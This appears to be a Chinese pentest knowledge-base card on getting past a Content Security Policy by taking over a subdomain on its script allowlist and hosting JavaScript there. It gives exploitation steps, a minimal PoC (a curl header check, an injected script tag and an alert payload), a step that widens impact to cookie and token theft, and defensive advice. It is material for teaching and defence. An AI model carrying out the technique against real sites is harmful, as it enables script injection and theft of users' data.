---
id: web-generic-xss-csp-whitelist-hijacked-subdomain-script
title: CSP 白名单包含可被劫持子域：接管子域后在白名单源托管恶意 JS，绕过 CSP 在目标页执行任意脚本
type: scenario
domain: web
path: web/generic/xss
technique: csp-whitelist-hijacked-subdomain-script-bypass
tags:
- xss
- csp
- csp-bypass
- subdomain-takeover
- whitelist
- script-src
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T19:20:18+08:00'
  notes: 已对照原文核对：CSP 作为可信主机白名单、『子域包含在白名单中即可绕过策略执行恶意客户端代码』、curl -sI 抓取 CSP 头示例均与原文一致；原文 CSP 示例头中的真实站点与统计域名未入卡（已用 target.example 占位）；原文未给端到端案例，卡内已注明最小结构示意；dedup_review 与既有 CSP 通配子域/JSONP/CDN gadget 绕过卡区分成立（未实测）
url: /docs/web/generic/xss/web-generic-xss-csp-whitelist-hijacked-subdomain-script/
draft: false
kb_aliases:
- CSP 白名单子域接管绕过
- CSP script-src 子域白名单
- 子域接管绕过 CSP
- hijacked subdomain CSP bypass
- CSP whitelist subdomain takeover
- 白名单子域托管恶意 JS
---

## 一句话结论

CSP 的白名单本质上是「允许哪些主机在应用上下文里执行客户端代码」的可信主机列表。如果目标 CSP（如 `script-src`）把某个子域列入白名单，而该子域可被接管，攻击者接管后在白名单源上托管恶意 JS，再从页面注入 `<script src="https://该子域/evil.js">`——策略会放行，恶意脚本在目标页执行，CSP 的 XSS 缓解被绕过。

## 原理

- CSP 的 `script-src` / `default-src` 等指令按来源白名单放行脚本加载；被列出的 host 被信任为可提供可执行代码。
- 若白名单含 `*.example.com` 或具体的 `sub.example.com`，而该子域悬空/可被接管，信任就转移给了攻击者：攻击者可让该 host 返回任意 JS。
- 即便页面存在注入点（如 HTML 注入），普通内联脚本会被 CSP 拦，但 `<script src="白名单子域/...">` 不会——于是绕过 CSP 执行恶意客户端代码。
- 原文建议检查目标的 CSP 响应头，看白名单里是否包含可接管的子域；示例为 `curl -sI <target> | grep -i "content-security-policy"`（原文示例头中可见 `script-src 'self' <部分主机>; ...` 这样的白名单），并指出「如果你的子域包含在白名单中，则可以使用子域绕过策略并在应用程序上执行恶意的客户端代码」。
- 同一思路也可用于 CSP 的其他指令（frame-src、img-src、connect-src 等，用于嵌入或外带），原文重点在脚本执行。

## 触发条件

- 目标 CSP 的 `script-src`（或 `default-src`）白名单包含可被接管的目标子域或其通配子域。
- 攻击者能接管该子域（悬空 DNS、废弃域名等，见核心卡）。
- 页面存在可注入 `<script src>` 的 HTML 注入点（或页面本身引用了该子域脚本，即二阶劫持），且策略没有用仅 nonce/hash 的无白名单方式（存在 nonce 时 host 白名单仍被允许）。
- 注意 CSP `'strict-dynamic'` 会使白名单 host 被忽略，需按实际策略判断。

## 利用步骤

1. `curl -sI https://target.example | grep -i content-security-policy` 抓取 CSP，列出 `script-src`/`default-src` 的主机清单与通配符。
2. 对白名单中的主机做子域接管排查（DNS/WHOIS/默认 404 指纹/能否重新声明），寻找可接管者。
3. 接管该子域，在其上部署恶意 JS（如 `alert(document.domain)` 或读取数据外带）。
4. 在目标可注入点构造 `<script src="https://hijacked.example.com/x.js"></script>`；若页面本身就引用该 host，则直接利用其响应。
5. 访问页面确认脚本执行；在授权范围内扩大：读非 HttpOnly Cookie、页面 token、发起写操作等。
6. 报告给出 CSP 响应头、白名单命中、接管证据与执行截图。

## PoC

```text
$ curl -sI https://target.example | grep -i "content-security-policy"
content-security-policy: default-src 'none'; script-src 'self' https://sub.target.example; ...
```

```html
<!-- 注入点 -->
<script src="https://sub.target.example/evil.js"></script>
```

```js
// evil.js（托管在接管后的白名单子域）
alert(document.domain);
```

说明：原文给出了抓取 CSP 头的示例和「子域在白名单中即可绕过策略执行恶意客户端代码」的一句话结论，未给出端到端案例；以上为最小结构示意，未在本地执行。

## 变体与关联

- CSP 通配子域白名单绕过（十六进制 IP 编码子域）：[[web-generic-xss-csp-wildcard-subdomain-hex-ip-host-bypass]]
- CSP 通配子域白名单 JSONP 绕过：[[web-generic-xss-csp-wildcard-subdomain-thirdparty-saas-jsonp]]
- CSP `'self'` JSONP 回调绕过：[[web-generic-xss-csp-self-jsonp-callback-bypass]]
- CSP frame-src 通配子域 + 兄弟子域 XSS：[[web-generic-xss-csp-frame-src-wildcard-subdomain-document-domain-parent-cookie]]
- 核心接管手法：[[web-generic-subdomain-takeover-dangling-dns-saas-custom-domain-claim]]
- 二阶子域名劫持：[[web-generic-xss-second-order-subdomain-takeover-thirdparty-script]]
- 边界：nonce/hash + `'strict-dynamic'` 时 host 白名单被忽略；页面没有注入点时需依赖已存在的引用（二阶）；被劫持子域若不在白名单则无效。

## 检测与防御

- 不要把可被接管/过期的子域放进 CSP 白名单；避免 `*.example.com` 这类宽泛通配。
- 用 nonce/hash + `'strict-dynamic'` 取代 host 白名单；可先用 CSP report-only 观测。
- 定期审计 CSP 白名单中的域名（DNS 解析、证书、是否悬空）；做好子域资产治理与接管监控。
- 检测信号：CSP 中列出的子域解析到第三方默认页/404；页面从合法白名单源加载陌生路径脚本。
